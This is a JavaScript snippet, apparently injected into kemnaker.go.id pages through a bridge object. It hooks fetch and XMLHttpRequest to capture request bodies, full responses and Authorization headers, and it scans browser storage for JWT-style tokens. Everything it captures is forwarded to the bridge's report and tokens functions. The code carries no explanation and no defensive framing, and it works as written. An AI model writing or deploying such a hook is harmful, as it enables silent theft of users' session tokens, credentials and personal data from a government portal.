(function () {
  if (window.__pmHooked) return;
  var B = window.PMBridge;
  if (!B) return;
  window.__pmHooked = true;

  function abs(u) { try { return new URL(String(u), location.href).href; } catch (e) { return String(u || ''); } }
  function ours(u) {
    try {
      var h = new URL(String(u), location.href).hostname;
      return h === 'kemnaker.go.id' || /\.kemnaker\.go\.id$/.test(h);
    } catch (e) { return false; }
  }
  function cut(s, n) { return typeof s === 'string' ? s.slice(0, n) : ''; }
  function bodyStr(b) {
    try {
      if (typeof b === 'string') return b;
      if (!b) return '';
      var o = {}, any = false;
      if ((typeof FormData !== 'undefined' && b instanceof FormData) ||
          (typeof URLSearchParams !== 'undefined' && b instanceof URLSearchParams)) {
        b.forEach(function (v, k) { o[k] = typeof v === 'string' ? v : '[file]'; any = true; });
        return any ? JSON.stringify(o) : '';
      }
    } catch (e) {}
    return '';
  }
  function rep(u, m, st, rq, rs, a) {
    try { B.report(abs(u), String(m || 'GET').toUpperCase(), st | 0, cut(rq, 20000), cut(rs, 300000), String(a || '')); } catch (e) {}
  }
  function authOf(h) {
    try {
      if (!h) return '';
      if (typeof Headers !== 'undefined' && h instanceof Headers) return h.get('Authorization') || '';
      if (Array.isArray(h)) {
        for (var i = 0; i < h.length; i++) if (String(h[i][0]).toLowerCase() === 'authorization') return h[i][1];
        return '';
      }
      for (var k in h) if (String(k).toLowerCase() === 'authorization') return h[k];
    } catch (e) {}
    return '';
  }

  var of = window.fetch;
  if (of) {
    window.fetch = function (input, init) {
      var url = '', method = 'GET', body = '', auth = '';
      try {
        url = typeof input === 'string' ? input : (input && input.url) || String(input);
        method = (init && init.method) || (input && input.method) || 'GET';
        body = bodyStr(init && init.body);
        auth = authOf(init && init.headers) || authOf(input && input.headers);
      } catch (e) {}
      var p = of.apply(this, arguments);
      if (ours(url)) {
        p.then(function (r) {
          try { r.clone().text().then(function (t) { rep(url, method, r.status, body, t, auth); }, function () {}); } catch (e) {}
        }, function () {});
      }
      return p;
    };
  }

  var X = XMLHttpRequest.prototype, oOpen = X.open, oSend = X.send, oSet = X.setRequestHeader;
  X.open = function (m, u) {
    try { this.__pm = { m: m, u: u, a: '' }; } catch (e) {}
    return oOpen.apply(this, arguments);
  };
  X.setRequestHeader = function (k, v) {
    try { if (this.__pm && String(k).toLowerCase() === 'authorization') this.__pm.a = v; } catch (e) {}
    return oSet.apply(this, arguments);
  };
  X.send = function (b) {
    var x = this;
    try {
      if (x.__pm && ours(x.__pm.u)) {
        var body = bodyStr(b);
        x.addEventListener('loadend', function () {
          try {
            var t = '';
            if (x.responseType === '' || x.responseType === 'text') t = x.responseText;
            else if (x.responseType === 'json') t = JSON.stringify(x.response);
            rep(x.__pm.u, x.__pm.m, x.status, body, t, x.__pm.a);
          } catch (e) {}
        });
      }
    } catch (e) {}
    return oSend.apply(this, arguments);
  };

  function scan() {
    try {
      var out = [];
      [window.localStorage, window.sessionStorage].forEach(function (s) {
        if (!s) return;
        for (var i = 0; i < s.length; i++) {
          var v = s.getItem(s.key(i)) || '';
          var m = v.match(/eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}/g);
          if (m) out = out.concat(m);
        }
      });
      if (out.length) B.tokens(JSON.stringify(out.slice(0, 6)));
    } catch (e) {}
  }
  scan();
  setTimeout(scan, 4000);
})();
